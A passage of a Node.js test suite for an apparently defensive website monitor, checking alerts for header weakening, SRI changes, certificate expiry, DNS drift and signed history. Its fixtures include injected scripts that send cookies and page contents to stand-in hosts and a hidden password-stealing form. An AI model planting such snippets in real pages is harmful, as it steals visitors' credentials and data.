/**
 * Castle Gate — continuous production monitor suite (castle-gate monitor ...).
 *
 * Everything runs on 127.0.0.1 inside this process (no internet): an HTTPS site (throwaway CA from
 * the `openssl` CLI, passed as operator --ca), a second HTTPS origin acting as a third-party CDN, a
 * plain-HTTP redirector, a webhook receiver, an injected DNS resolver stub, offline OSV/KEV/EPSS
 * fixtures and a temporary git repository. Nothing is pushed, deployed or sent anywhere.
 */

'use strict';

const { describe, it, before, after } = require('node:test');
const assert = require('node:assert');
const path = require('node:path');
const fs = require('node:fs');
const os = require('node:os');
const http = require('node:http');
const http2 = require('node:http2');
const crypto = require('node:crypto');
const { execFileSync } = require('node:child_process');

const monitor = require('../castle-gate/monitor');
const history = require('../castle-gate/monitor/history');
const { runCli } = require('../castle-gate/cli/bin');
const live = require('../castle-gate/evidence/live/live-site-probe');
const { generateKeyPair } = require('../castle-gate/crypto/signing-key');

const NO_OPENSSL = (() => {
  try { execFileSync('openssl', ['version'], { stdio: 'ignore' }); return false; } catch (e) { return 'openssl CLI not available: TLS monitor tests skipped'; }
})();
const NO_GIT = (() => {
  try { execFileSync('git', ['--version'], { stdio: 'ignore' }); return false; } catch (e) { return 'git not available'; }
})();

let WORK; let PKI; let KEYS; let KEYFILE; let PUBFILE;
const servers = [];
const tmp = (p) => fs.mkdtempSync(path.join(WORK, p));

function makePki() {
  const dir = tmp('pki-');
  const o = (...a) => execFileSync('openssl', a, { cwd: dir, stdio: 'ignore' });
  o('req', '-x509', '-newkey', 'ec', '-pkeyopt', 'ec_paramgen_curve:P-256', '-nodes', '-keyout', 'ca.key', '-out', 'ca.pem', '-days', '3650',
    '-subj', '/CN=Castle Gate Monitor Test CA', '-addext', 'basicConstraints=critical,CA:TRUE', '-addext', 'keyUsage=critical,keyCertSign,cRLSign');
  fs.writeFileSync(path.join(dir, 'ext.cnf'), 'subjectAltName=DNS:localhost\nbasicConstraints=CA:FALSE\nkeyUsage=critical,digitalSignature\nextendedKeyUsage=serverAuth\n');
  const leaf = (name, days) => {
    o('req', '-newkey', 'ec', '-pkeyopt', 'ec_paramgen_curve:P-256', '-nodes', '-keyout', `${name}.key`, '-out', `${name}.csr`, '-subj', '/CN=localhost');
    o('x509', '-req', '-in', `${name}.csr`, '-CA', 'ca.pem', '-CAkey', 'ca.key', '-CAcreateserial', '-out', `${name}.pem`, '-days', String(days), '-extfile', 'ext.cnf');
  };
  leaf('leaf', 365);
  leaf('short', 10);
  const r = (n) => fs.readFileSync(path.join(dir, n));
  return { caPath: path.join(dir, 'ca.pem'), leaf: r('leaf.pem'), key: r('leaf.key'), shortLeaf: r('short.pem'), shortKey: r('short.key') };
}

function listen(server) {
  servers.push(server);
  return new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(server.address().port)));
}

const LIB_JS = 'window.castleLib = function () { return 42; };\n';
const APP_JS = 'document.documentElement.dataset.app = "ok";\n';
const sri = (body, alg = 'sha384') => `${alg}-${crypto.createHash(alg).update(body).digest('base64')}`;

const GOOD_HEADERS = () => ({
  'strict-transport-security': 'max-age=63072000; includeSubDomains; preload',
  'x-frame-options': 'DENY',
  'x-content-type-options': 'nosniff',
  'referrer-policy': 'strict-origin-when-cross-origin',
  'permissions-policy': 'camera=(), microphone=(), geolocation=()'
});

/** Mutable fixture site: tests change `state` between runs. */
function makeSite() {
  const state = { headers: {}, libSri: true, extraHead: '', extraBody: '', libBody: LIB_JS, tpPort: 0, port: 0 };
  const handler = (req, res) => {
    const url = new URL(req.url, 'https://localhost');
    const nonce = crypto.randomBytes(12).toString('base64');
    const send = (status, type, body, extra = {}) => {
      const h = { ...GOOD_HEADERS(), 'content-type': type, ...extra, ...state.headers };
      for (const [k, v] of Object.entries(h)) if (v !== null && v !== undefined) res.setHeader(k, v);
      res.statusCode = status;
      res.end(body);
    };
    if (url.pathname === '/') {
      const csp = `default-src 'self'; script-src 'self' 'nonce-${nonce}' https://localhost:${state.tpPort}; object-src 'none'; base-uri 'none'; frame-ancestors 'none'`;
      const html = '<!doctype html><html lang="es"><head><title>Castle Test</title>' +
        `<meta name="csrf-token" content="${crypto.randomBytes(8).toString('hex')}">` +
        `<script nonce="${nonce}" src="/app.js" integrity="${sri(APP_JS)}"></script>` +
        `<script src="https://localhost:${state.tpPort}/lib.js"${state.libSri ? ` integrity="${sri(LIB_JS)}"` : ''} crossorigin="anonymous"></script>` +
        `<script nonce="${nonce}">window.castle = 1;</script>${state.extraHead}</head><body><main><h1>Bienvenido a Castle Test</h1>` +
        '<p>Servicios de cerrajeria profesional con atencion las veinticuatro horas del dia en toda la ciudad.</p>'.repeat(3) +
        `<p>Generado ${new Date().toISOString()}</p><form action="/contacto" method="post"><input type="hidden" name="csrf" value="${crypto.randomBytes(8).toString('hex')}"><input name="email"></form>` +
        `<a href="https://partner.example/">Socio</a>${state.extraBody}</main></body></html>`;
      return send(200, 'text/html; charset=utf-8', html, { 'content-security-policy': csp, 'cache-control': 'no-cache' });
    }
    if (url.pathname === '/app.js') return send(200, 'text/javascript', APP_JS, { 'cache-control': 'public, max-age=31536000, immutable' });
    return send(404, 'text/html', '<h1>404</h1>');
  };
  return { state, handler };
}

async function startSite() {
  const site = makeSite();
  const server = http2.createSecureServer({ key: PKI.key, cert: PKI.leaf, allowHTTP1: true }, site.handler);
  server.on('session', (s) => s.on('error', () => {}));
  site.server = server;
  site.state.port = await listen(server);
  const cdn = http2.createSecureServer({ key: PKI.key, cert: PKI.leaf, allowHTTP1: true }, (req, res) => {
    res.setHeader('access-control-allow-origin', '*');
    res.setHeader('content-type', 'text/javascript');
    res.end(req.url.startsWith('/lib.js') ? site.state.libBody : 'window.skim=1;');
  });
  cdn.on('session', (s) => s.on('error', () => {}));
  site.state.tpPort = await listen(cdn);
  site.redirector = await listen(http.createServer((req, res) => { res.writeHead(301, { location: `https://localhost:${site.state.port}${req.url}` }); res.end(); }));
  site.url = `https://localhost:${site.state.port}/`;
  return site;
}

/** DNS stub for "castle-test.example" style records (node:dns.promises.Resolver shape). */
function dnsStub(records) {
  const nx = () => Object.assign(new Error('queryA ENOTFOUND'), { code: 'ENOTFOUND' });
  const nodata = () => Object.assign(new Error('ENODATA'), { code: 'ENODATA' });
  const get = (type) => async (name) => {
    const r = (records[name] || {})[type];
    if (r === 'NX') throw nx();
    if (r === undefined) { if (records[name] === undefined) throw nx(); throw nodata(); }
    return r;
  };
  return { resolve4: get('A'), resolve6: get('AAAA'), resolveCname: get('CNAME'), resolveNs: get('NS'), resolveMx: get('MX'), resolveCaa: get('CAA'), resolveTxt: get('TXT') };
}
const baseDns = () => ({
  localhost: { A: ['127.0.0.1'] },
  'castle-test.example': { NS: ['ns1.dns.example', 'ns2.dns.example'], MX: [{ priority: 10, exchange: 'mx.mail.example' }], TXT: [['v=spf1 include:mail.example -all']], CAA: [{ critical: 0, issue: 'letsencrypt.org' }] },
  '_dmarc.castle-test.example': { TXT: [['v=DMARC1; p=reject']] },
  'docs.castle-test.example': { CNAME: ['castle-docs.github.io'] },
  'castle-docs.github.io': { A: ['185.199.108.153'] }
});

/** The stub resolves the site host "localhost" and climbs to castle-test.example via a CNAME-free alias table. */
function resolverFor(records) {
  const s = dnsStub(records);
  // Treat "localhost" as living in the castle-test.example zone for apex discovery.
  const wrap = (fn) => async (name) => fn(name === 'localhost' ? 'localhost' : name);
  return { ...s, resolveNs: async (name) => (name === 'localhost' ? s.resolveNs('castle-test.example') : s.resolveNs(name)), resolveMx: wrap(s.resolveMx), resolveCaa: async (name) => (name === 'localhost' ? s.resolveCaa('castle-test.example') : s.resolveCaa(name)) };
}

async function baselineFor(site, extra = {}) {
  const config = { subdomains: ['docs.castle-test.example'], ...(extra.config || {}) };
  const { doc } = await monitor.createBaseline({ siteUrl: site.url, config, ca: live.internals.readLiveCa(PKI.caPath), httpPort: site.redirector, resolver: extra.resolver || resolverFor(baseDns()), privateKeyPem: KEYS.privateKeyPem });
  const file = path.join(tmp('baseline-'), 'baseline.json');
  fs.writeFileSync(file, JSON.stringify(doc));
  return file;
}

async function run(site, baselinePath, stateDir, extra = {}) {
  return monitor.runSiteMonitor({ siteUrl: site.url, baselinePath, stateDir, privateKeyPem: KEYS.privateKeyPem, ca: live.internals.readLiveCa(PKI.caPath), httpPort: site.redirector, resolver: extra.resolver || resolverFor(baseDns()), ...extra });
}

const nonInfo = (alerts) => alerts.filter(a => a.severity !== 'INFO');
const byType = (alerts, t) => alerts.filter(a => a.type === t);

before(() => {
  WORK = fs.mkdtempSync(path.join(os.tmpdir(), 'castle-monitor-test-'));
  if (!NO_OPENSSL) PKI = makePki();
  KEYS = generateKeyPair();
  const kd = tmp('keys-');
  KEYFILE = path.join(kd, 'operator-private.pem'); PUBFILE = path.join(kd, 'operator-public.pem');
  fs.writeFileSync(KEYFILE, KEYS.privateKeyPem, { mode: 0o600 });
  fs.writeFileSync(PUBFILE, KEYS.publicKeyPem);
});
after(async () => {
  for (const s of servers) { try { s.close(); } catch (e) { /* ignore */ } }
  fs.rmSync(WORK, { recursive: true, force: true });
});

describe('monitor: site observation vs signed baseline', { skip: NO_OPENSSL }, () => {
  it('clean run against its own baseline => no alerts, signed entry appended', async () => {
    const site = await startSite();
    const b = await baselineFor(site);
    const state = tmp('state-');
    const r1 = await run(site, b, state);
    assert.deepStrictEqual(r1.alerts.map(a => `${a.severity} ${a.title}`), []);
    assert.strictEqual(monitor.exitCodeFor(r1.alerts), 0);
    assert.strictEqual(r1.entry.seq, 0);
    const obs = r1.observation.site;
    assert.strictEqual(obs.cqs_controls['SEC-01.1'].status, 'PASS');
    assert.strictEqual(obs.cqs_controls['SEC-01.2'].status, 'PASS');
    assert.ok(obs.resources.filter(x => x.fetched).length >= 2, 'same-origin and third-party scripts hashed');
    assert.ok(obs.resources.every(x => (x.sri || []).every(s => s.match)), 'declared SRI verified');
    assert.ok(obs.script_inventory.some(x => x.kind === 'inline'), 'inline scripts inventoried (PCI 6.4.3)');
    assert.match(obs.coverage.dnssec, /^UNEXECUTED/);
    assert.match(obs.coverage.blocklist, /^UNEXECUTED/, 'no key => blocklist UNEXECUTED, never PASS');
    assert.ok(obs.limits.requests_used <= obs.limits.max_requests);
    const r2 = await run(site, b, state);
    assert.strictEqual(r2.alerts.length, 0);
    assert.strictEqual(r2.entry.seq, 1);
    const v = history.verifyHistory(state, KEYS.publicKeyPem);
    assert.ok(v.valid, v.errors.join('; '));
    assert.strictEqual(v.streams[0].entries, 2);
  });

  it('weakened security header => HIGH header-weakened alert; strengthening is INFO only', async () => {
    const site = await startSite();
    const b = await baselineFor(site);
    const state = tmp('state-');
    site.state.headers = { 'strict-transport-security': 'max-age=300', 'cross-origin-opener-policy': 'same-origin' };
    const r = await run(site, b, state);
    const weak = byType(r.alerts, 'header-weakened');
    assert.ok(weak.some(a => a.severity === 'HIGH' && /strict-transport-security/.test(a.title) && /max-age lowered/.test(a.title)), JSON.stringify(r.alerts.map(a => a.title)));
    assert.ok(weak.some(a => /includeSubDomains|include_subdomains/i.test(a.title)));
    assert.ok(byType(r.alerts, 'header-strengthened').every(a => a.severity === 'INFO'));
    assert.ok(byType(r.alerts, 'header-strengthened').some(a => /cross-origin-opener-policy/.test(a.title)));
    assert.strictEqual(monitor.exitCodeFor(r.alerts), 1);
    assert.ok(r.alerts.every(a => a.auto_action === 'none'), 'alerts never trigger deploy/rollback');
  });

  it('injected third-party script, hidden spam link and hijacked form => alerts', async () => {
    const site = await startSite();
    const b = await baselineFor(site);
    const evil = http2.createSecureServer({ key: PKI.key, cert: PKI.leaf, allowHTTP1: true }, (req, res) => { res.setHeader('content-type', 'text/javascript'); res.end('fetch("https://collector.invalid/?c="+document.cookie)'); });
    evil.on('session', (s) => s.on('error', () => {}));
    const evilPort = await listen(evil);
    site.state.extraHead = `<script src="https://localhost:${evilPort}/skim.js"></script>`;
    site.state.extraBody = '<div style="display:none"><a href="https://cheap-pills.example/buy">viagra online pharmacy</a></div><form action="https://collector.example/steal"><input type="password" name="p"></form>';
    const r = await run(site, b, tmp('state-'));
    const s = byType(r.alerts, 'new-third-party-script');
    assert.strictEqual(s.length, 1, JSON.stringify(r.alerts.map(a => a.title)));
    assert.strictEqual(s[0].severity, 'HIGH');
    assert.ok(s[0].standards.includes('PCI DSS 4.0.1 6.4.3'));
    assert.ok(byType(r.alerts, 'hidden-spam-link').some(a => a.severity === 'HIGH'));
    assert.ok(byType(r.alerts, 'new-form-action-origin').some(a => a.severity === 'CRITICAL'), 'password form posting to a new origin');
    assert.ok(r.observation.site.resources.some(x => x.url.includes(`:${evilPort}/skim.js`) && x.fetched && x.sha256), 'injected script fetched and hashed as evidence');
  });

  it('SRI attribute removed => sri-removed; third-party content swapped under SRI => sri-mismatch CRITICAL', async () => {
    const site = await startSite();
    const b = await baselineFor(site);
    const state = tmp('state-');
    site.state.libSri = false;
    const r = await run(site, b, state);
    assert.ok(byType(r.alerts, 'sri-removed').some(a => a.severity === 'HIGH' && a.title.includes('/lib.js')), JSON.stringify(r.alerts.map(a => a.title)));
    site.state.libSri = true;
    site.state.libBody = LIB_JS + 'new Image().src="https://exfil.invalid/?d="+btoa(document.body.innerHTML);\n';
    const r2 = await run(site, b, state);
    const mm = byType(r2.alerts, 'sri-mismatch');
    assert.strictEqual(mm.length, 1);
    assert.strictEqual(mm[0].severity, 'CRITICAL');
    assert.strictEqual(mm[0].status, 'new');
    const resolved = r2.resolved.map(x => x.type);
    assert.ok(resolved.includes('sri-removed'), 'restored SRI reported as resolved');
  });

  it('certificate near expiry => tiered alert (10 days => HIGH "<= 14 days") plus rotation alert', async () => {
    const site = await startSite();
    const noCaa = baseDns();
    delete noCaa['castle-test.example'].CAA; // the throwaway test CA is not a public CA named in CAA
    const b = await baselineFor(site, { resolver: resolverFor(noCaa) });
    site.server.setSecureContext({ key: PKI.shortKey, cert: PKI.shortLeaf });
    const r = await run(site, b, tmp('state-'), { resolver: resolverFor(noCaa) });
    const exp = byType(r.alerts, 'tls-expiry');
    assert.strictEqual(exp.length, 1, JSON.stringify(r.alerts.map(a => a.title)));
    assert.strictEqual(exp[0].severity, 'HIGH');
    assert.strictEqual(exp[0].evidence.tier, '<= 14 days');
    const rot = byType(r.alerts, 'tls-cert-changed');
    assert.strictEqual(rot.length, 1);
    assert.strictEqual(rot[0].severity, 'MEDIUM', 'new key, same issuer');
    assert.ok(!byType(r.alerts, 'cqs-control-regression').length, 'SEC-01.1 regression is explained by the tls-expiry alert');
    const chain = r.observation.site.tls.verified.chain;
    assert.strictEqual(chain[0].signature_algorithm, 'ecdsa-with-SHA256');
    assert.strictEqual(chain[0].key_type, 'ec');
    // tiers
    const ev = require('../castle-gate/monitor/evaluator');
    assert.deepStrictEqual(ev.EXPIRY_TIERS.map(t => [t[0], t[1]]), [[0, 'CRITICAL'], [7, 'CRITICAL'], [14, 'HIGH'], [30, 'MEDIUM'], [60, 'LOW']]);
  });

  it('DNS drift via injected resolver: NS change HIGH, CAA removal HIGH, dangling CNAME CRITICAL', async () => {
    const site = await startSite();
    const b = await baselineFor(site);
    const changed = baseDns();
    changed['castle-test.example'].NS = ['ns1.attacker-dns.example', 'ns2.attacker-dns.example'];
    delete changed['castle-test.example'].CAA;
    changed['castle-docs.github.io'] = { A: 'NX' };
    delete changed['castle-docs.github.io'];
    const r = await run(site, b, tmp('state-'), { resolver: resolverFor(changed) });
    const drift = byType(r.alerts, 'dns-drift');
    assert.ok(drift.some(a => a.evidence.record === 'NS' && a.severity === 'HIGH'), JSON.stringify(r.alerts.map(a => a.title)));
    assert.ok(drift.some(a => a.evidence.record === 'CAA' && a.severity === 'HIGH'));
    const dangling = byType(r.alerts, 'dangling-cname');
    assert.strictEqual(dangling.length, 1, JSON.stringify(r.alerts.map(a => a.title)));
    assert.strictEqual(dangling[0].severity, 'CRITICAL', 'CNAME to a takeover-prone provider whose target no longer resolves');
    assert.strictEqual(dangling[0].evidence.provider, 'GitHub Pages');
    assert.match(r.observation.site.coverage.dnssec, /^UNEXECUTED/);
  });

  it('CT fixture and blocklist fixture providers are pluggable (unauthorized issuer => CRITICAL)', async () => {
    const site = await startSite();
    const ctFile = path.join(tmp('ct-'), 'ct.json');
    fs.writeFileSync(ctFile, JSON.stringify([{ id: 1, issuer_name: 'C=US, O=Let\'s Encrypt, CN=R11', name_value: 'localhost', not_before: '2026-12-01T00:00:00', not_after: '2027-03-01T00:00:00', serial_number: '01' }]));
    const ct = monitor.providers.fixtureCtProvider(ctFile);
    const { doc } = await monitor.createBaseline({ siteUrl: site.url, config: {}, ca: live.internals.readLiveCa(PKI.caPath), httpPort: site.redirector, resolver: resolverFor(baseDns()), privateKeyPem: KEYS.privateKeyPem, ctProvider: ct });
    const b = path.join(tmp('baseline-'), 'b.json');
    fs.writeFileSync(b, JSON.stringify(doc));
    fs.writeFileSync(ctFile, JSON.stringify([{ id: 1, issuer_name: 'C=US, O=Let\'s Encrypt, CN=R11', name_value: 'localhost', serial_number: '01' }, { id: 2, issuer_name: 'C=XX, O=Rogue Issuing CA, CN=Rogue', name_value: 'localhost', serial_number: '02' }]));
    const blFile = path.join(tmp('bl-'), 'bl.json');
    fs.writeFileSync(blFile, JSON.stringify({ listed: [{ url: site.url, threat: 'SOCIAL_ENGINEERING' }] }));
    const r = await run(site, b, tmp('state-'), { ctProvider: ct, blocklistProvider: monitor.providers.fixtureBlocklistProvider(blFile) });
    assert.ok(byType(r.alerts, 'ct-unauthorized-issuance').some(a => a.severity === 'CRITICAL' && a.evidence.id === '2'), JSON.stringify(r.alerts.map(a => a.title)));
    assert.ok(!r.alerts.some(a => a.evidence && a.evidence.id === '1'), 'already-known CT entry is not re-alerted');
    assert.ok(byType(r.alerts, 'blocklisted').some(a => a.severity === 'CRITICAL'));
    assert.strictEqual(monitor.providers.blocklistFromEnv({}), null, 'no key => no provider');
    assert.strictEqual(monitor.providers.issuerAuthorizedByCaa("O=Let's Encrypt", ['0 issue letsencrypt.org']), true);
    assert.strictEqual(monitor.providers.issuerAuthorizedByCaa('O=DigiCert Inc', ['0 issue letsencrypt.org']), false);
  });

  it('webhook notifier is opt-in, local, and sends only NEW alerts', async () => {
    const site = await startSite();
    const b = await baselineFor(site);
    const got = [];
    const hookPort = await listen(http.createServer((req, res) => { let d = ''; req.on('data', c => { d += c; }); req.on('end', () => { got.push({ body: JSON.parse(d), sig: req.headers['x-castle-gate-signature'] }); res.end('ok'); }); }));
    const notifier = monitor.alerts.createWebhookNotifier(`http://127.0.0.1:${hookPort}/hook`, { secret: 's3cret' });
    const state = tmp('state-');
    const r0 = await run(site, b, state, { notifier });
    assert.strictEqual(r0.notification.delivered, false);
    assert.strictEqual(got.length, 0);
    site.state.headers = { 'x-frame-options': null };
    const r1 = await run(site, b, state, { notifier });
    assert.strictEqual(r1.notification.delivered, true);
    assert.strictEqual(got.length, 1);
    assert.ok(got[0].body.alerts.every(a => a.status === 'new' && a.auto_action === 'none'));
    assert.match(got[0].sig, /^sha256=[0-9a-f]{64}$/);
    const r2 = await run(site, b, state, { notifier });
    assert.ok(r2.alerts.length && r2.alerts.every(a => a.status === 'ongoing'));
    assert.strictEqual(got.length, 1, 'ongoing alerts are not re-sent');
    assert.ok(r2.alerts.every(a => a.first_seen === r1.alerts.find(x => x.dedup_key === a.dedup_key).first_seen));
    assert.throws(() => monitor.alerts.createWebhookNotifier('http://hooks.example.com/x'), /https/);
  });
});

describe('monitor: signed hash-chained history', { skip: NO_OPENSSL }, () => {
  async function twoEntries() {
    const site = await startSite();
    const b = await baselineFor(site);
    const state = tmp('state-');
    await run(site, b, state);
    site.state.headers = { 'referrer-policy': 'unsafe-url' };
    await run(site, b, state);
    await run(site, b, state);
    const stream = history.streamFor(site.url);
    return { site, b, state, file: path.join(history.streamDir(state, stream), 'history.jsonl') };
  }

  it('tampered entry, deleted entry, reordered entries and truncation are all detected; run refuses to append', async () => {
    const { site, b, state, file } = await twoEntries();
    assert.ok(history.verifyHistory(state, KEYS.publicKeyPem).valid);
    const original = fs.readFileSync(file, 'utf8');
    const lines = original.split('\n').filter(Boolean);

    // 1. edit an alert's severity in entry 1
    const e1 = JSON.parse(lines[1]);
    e1.entry.alerts[0].severity = 'INFO';
    fs.writeFileSync(file, [lines[0], JSON.stringify(e1), lines[2]].join('\n') + '\n');
    let v = history.verifyHistory(state, KEYS.publicKeyPem);
    assert.strictEqual(v.valid, false);
    assert.ok(v.errors.some(e => /entry 1: entry_sha256 mismatch/.test(e)) && v.errors.some(e => /entry 1: signature invalid/.test(e)), v.errors.join('\n'));
    await assert.rejects(run(site, b, state), (e) => e.code === 'HISTORY_INVALID');
    assert.strictEqual(fs.readFileSync(file, 'utf8').split('\n').filter(Boolean).length, 3, 'nothing appended to a broken chain');

    // 2. gap (delete the middle entry)
    fs.writeFileSync(file, [lines[0], lines[2]].join('\n') + '\n');
    v = history.verifyHistory(state, KEYS.publicKeyPem);
    assert.ok(v.errors.some(e => /gap|seq/.test(e)) && v.errors.some(e => /chain broken/.test(e)));

    // 3. reorder
    fs.writeFileSync(file, [lines[0], lines[2], lines[1]].join('\n') + '\n');
    assert.strictEqual(history.verifyHistory(state, KEYS.publicKeyPem).valid, false);

    // 4. truncation of the tail (head.json still points at entry 2)
    fs.writeFileSync(file, [lines[0], lines[1]].join('\n') + '\n');
    v = history.verifyHistory(state, KEYS.publicKeyPem);
    assert.ok(v.errors.some(e => /head\.json points at seq 2/.test(e)), v.errors.join('\n'));

    // 5. wrong key
    fs.writeFileSync(file, original);
    assert.ok(history.verifyHistory(state, KEYS.publicKeyPem).valid);
    assert.strictEqual(history.verifyHistory(state, generateKeyPair().publicKeyPem).valid, false);

    // 6. CLI verify
    assert.strictEqual(await runCli(['monitor', 'verify', '--state-dir', state, '--pubkey', PUBFILE]), 0);
    fs.writeFileSync(file, original.replace('"seq":1', '"seq":7'));
    assert.strictEqual(await runCli(['monitor', 'verify', '--state-dir', state, '--pubkey', PUBFILE]), 1);
  });

  it('merkle root follows RFC 6962 shape and --expect-head detects rollback', async () => {
    const { state } = await twoEntries();
    const v = history.verifyHistory(state, KEYS.publicKeyPem);
    const s = v.streams[0];
    assert.match(s.merkle_root, /^[0-9a-f]{64}$/);
    assert.ok(history.verifyHistory(state, KEYS.publicKeyPem, { expectHead: s.head_entry_sha256 }).valid);
    assert.strictEqual(history.verifyHistory(state, KEYS.publicKeyPem, { expectHead: 'a'.repeat(64) }).valid, false);
    const h = (x) => crypto.createHash('sha256').update(x).digest();
    const leaf = (x) => h(Buffer.concat([Buffer.from([0]), Buffer.from(x, 'hex')]));
    const node = (l, r) => h(Buffer.concat([Buffer.from([1]), l, r]));
    const a = 'a'.repeat(64); const bb = 'b'.repeat(64); const c = 'c'.repeat(64);
    assert.strictEqual(history.merkleRoot([a, bb, c]), node(node(leaf(a), leaf(bb)), leaf(c)).toString('hex'));
  });

  it('baseline signature is enforced (edited baseline => refused)', async () => {
    const site = await startSite();
    const b = await baselineFor(site);
    const doc = JSON.parse(fs.readFileSync(b, 'utf8'));
    doc.baseline.observation.pages[0].policy.hsts.max_age = 1;
    fs.writeFileSync(b, JSON.stringify(doc));
    await assert.rejects(run(site, b, tmp('state-')), /baseline signature invalid/);
  });
});

// ------------------------------------------------------------------------------------------------
// Vulnerability watch (offline OSV dump + CISA KEV + EPSS) and remediation prep
// ------------------------------------------------------------------------------------------------

function osvRecord(id, pkg, ranges, extra = {}) {
  return { schema_version: '1.6.0', id, modified: '2026-12-20T00:00:00Z', published: '2026-12-19T00:00:00Z', summary: `${pkg} test advisory ${id}`, affected: [{ package: { ecosystem: 'npm', name: pkg }, ranges: [{ type: 'SEMVER', events: ranges }] }], references: [{ type: 'ADVISORY', url: `https://github.com/advisories/${id}` }], ...extra };
}

function lockfile(deps) {
  const packages = { '': { name: 'castle-demo-site', version: '1.0.0', dependencies: { 'castle-demo-lib': '^1.2.0' } } };
  for (const [p, v] of Object.entries(deps)) packages[`node_modules/${p}`] = { version: v, resolved: `https://registry.npmjs.org/${p}/-/${p.split('/').pop()}-${v}.tgz`, integrity: `sha512-${crypto.createHash('sha512').update(p + v).digest('base64')}` };
  return { name: 'castle-demo-site', version: '1.0.0', lockfileVersion: 3, requires: true, packages };
}

function intelDir() {
  const dir = tmp('osv-');
  fs.mkdirSync(path.join(dir, 'npm'));
  const w = (rec) => fs.writeFileSync(path.join(dir, 'npm', `${rec.id}.json`), JSON.stringify(rec));
  w(osvRecord('GHSA-aaaa-bbbb-cccc', 'transitive-lib', [{ introduced: '0' }, { fixed: '2.0.1' }], { aliases: ['CVE-2026-1000'], severity: [{ type: 'CVSS_V3', score: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:L/A:N' }] }));
  w(osvRecord('GHSA-not-affected', 'castle-demo-lib', [{ introduced: '0' }, { fixed: '1.0.0' }]));
  w({ ...osvRecord('GHSA-withdrawn', 'castle-demo-lib', [{ introduced: '0' }]), withdrawn: '2026-01-01T00:00:00Z' });
  return { dir, w };
}

describe('monitor vulns: new advisories for already-deployed packages', () => {
  it('OSV offline dump: only NEW advisories alert; KEV outranks CVSS 9.8; signed into history', async () => {
    const work = tmp('vulns-');
    const sbom = path.join(work, 'package-lock.json');
    fs.writeFileSync(sbom, JSON.stringify(lockfile({ 'castle-demo-lib': '1.2.3', 'transitive-lib': '2.0.0', 'other-lib': '3.0.0' })));
    const { dir, w } = intelDir();
    const kev = path.join(work, 'kev.json');
    fs.writeFileSync(kev, JSON.stringify({ title: 'CISA KEV (fixture)', catalogVersion: '2026.12.29', dateReleased: '2026-12-29T00:00:00Z', count: 1, vulnerabilities: [{ cveID: 'CVE-2026-2000', vendorProject: 'castle', product: 'demo-lib', dateAdded: '2026-12-28', dueDate: '2027-01-18', requiredAction: 'Apply updates.' }] }));
    const epss = path.join(work, 'epss.csv');
    fs.writeFileSync(epss, '#model_version:v2025.03.14,score_date:2026-12-29T00:00:00+0000\ncve,epss,percentile\nCVE-2026-1000,0.02,0.6\nCVE-2026-2000,0.91,0.99\nCVE-2026-3000,0.10,0.9\n');
    const state = tmp('state-');
    const opts = { sbomPath: sbom, intelSource: dir, kevPath: kev, epssPath: epss, stateDir: state, privateKeyPem: KEYS.privateKeyPem, stream: 'castle-demo-site' };

    const r1 = await monitor.runVulnsOnly(opts);
    assert.deepStrictEqual(r1.observation.vulns.matches.map(m => m.key), ['transitive-lib@2.0.0#CVE-2026-1000']);
    assert.strictEqual(r1.alerts[0].status, 'new');
    assert.strictEqual(r1.alerts[0].severity, 'MEDIUM');

    // A new advisory is published for castle-demo-lib (in KEV) and a CVSS 9.8 one for other-lib.
    w(osvRecord('GHSA-kev1-kev2-kev3', 'castle-demo-lib', [{ introduced: '1.0.0' }, { fixed: '1.2.4' }, { introduced: '2.0.0' }, { fixed: '2.0.5' }], { aliases: ['CVE-2026-2000'], severity: [{ type: 'CVSS_V3', score: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N' }] }));
    w(osvRecord('CVE-2026-2000', 'castle-demo-lib', [{ introduced: '1.0.0' }, { fixed: '1.2.4' }], { aliases: ['GHSA-kev1-kev2-kev3'] })); // same vuln from another source
    w(osvRecord('GHSA-crit-crit-crit', 'other-lib', [{ introduced: '3.0.0' }, { last_affected: '3.0.0' }], { aliases: ['CVE-2026-3000'], severity: [{ type: 'CVSS_V3', score: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H' }] }));
    const r2 = await monitor.runVulnsOnly(opts);
    const v = r2.observation.vulns;
    assert.deepStrictEqual(v.new_keys.sort(), ['castle-demo-lib@1.2.3#CVE-2026-2000', 'other-lib@3.0.0#CVE-2026-3000']);
    assert.strictEqual(v.matches.length, 3, 'GHSA + CVE duplicates collapse into one finding');
    assert.strictEqual(v.matches[0].package, 'castle-demo-lib', 'KEV first');
    assert.strictEqual(v.matches[0].priority_rank, 1);
    assert.match(v.matches[0].priority_reason, /CISA KEV/);
    assert.strictEqual(v.matches[1].package, 'other-lib', 'CVSS >= 9 second');
    assert.strictEqual(v.matches[1].cvss.score, 9.8);
    assert.deepStrictEqual(v.matches[0].fixed_versions, ['1.2.4', '2.0.5']);
    const kevAlert = r2.alerts.find(a => a.evidence.package === 'castle-demo-lib');
    assert.strictEqual(kevAlert.severity, 'CRITICAL');
    assert.strictEqual(kevAlert.status, 'new');
    assert.ok(kevAlert.standards.some(s => /KEV/.test(s)));
    assert.match(kevAlert.recommended_action, /monitor remediate/);
    assert.strictEqual(r2.alerts.find(a => a.evidence.package === 'transitive-lib').status, 'ongoing');
    assert.strictEqual(monitor.exitCodeFor(r2.alerts), 1);
    assert.ok(history.verifyHistory(state, KEYS.publicKeyPem).valid);
    assert.strictEqual(r2.entry.kind, 'vuln-watch');

    // CLI: strict flags + same history
    assert.strictEqual(await runCli(['monitor', 'vulns', '--sbom', sbom, '--intel', dir, '--kev', kev, '--epss', epss, '--state-dir', state, '--key', KEYFILE, '--stream', 'castle-demo-site', '--json']), 1);
    assert.strictEqual(await runCli(['monitor', 'vulns', '--sbom', sbom, '--intel', dir, '--state-dir', state, '--key', KEYFILE, '--level', 'C3']), 3);
    const empty = tmp('empty-intel-');
    assert.strictEqual(await runCli(['monitor', 'vulns', '--sbom', sbom, '--intel', empty, '--state-dir', state, '--key', KEYFILE, '--stream', 'castle-demo-site']), 3, 'empty intel never means "no vulnerabilities"');
  });

  it('CycloneDX SBOM input and OSV querybatch API mode (local server)', async () => {
    const { dir } = intelDir();
    const work = tmp('cdx-');
    const cdx = path.join(work, 'bom.json');
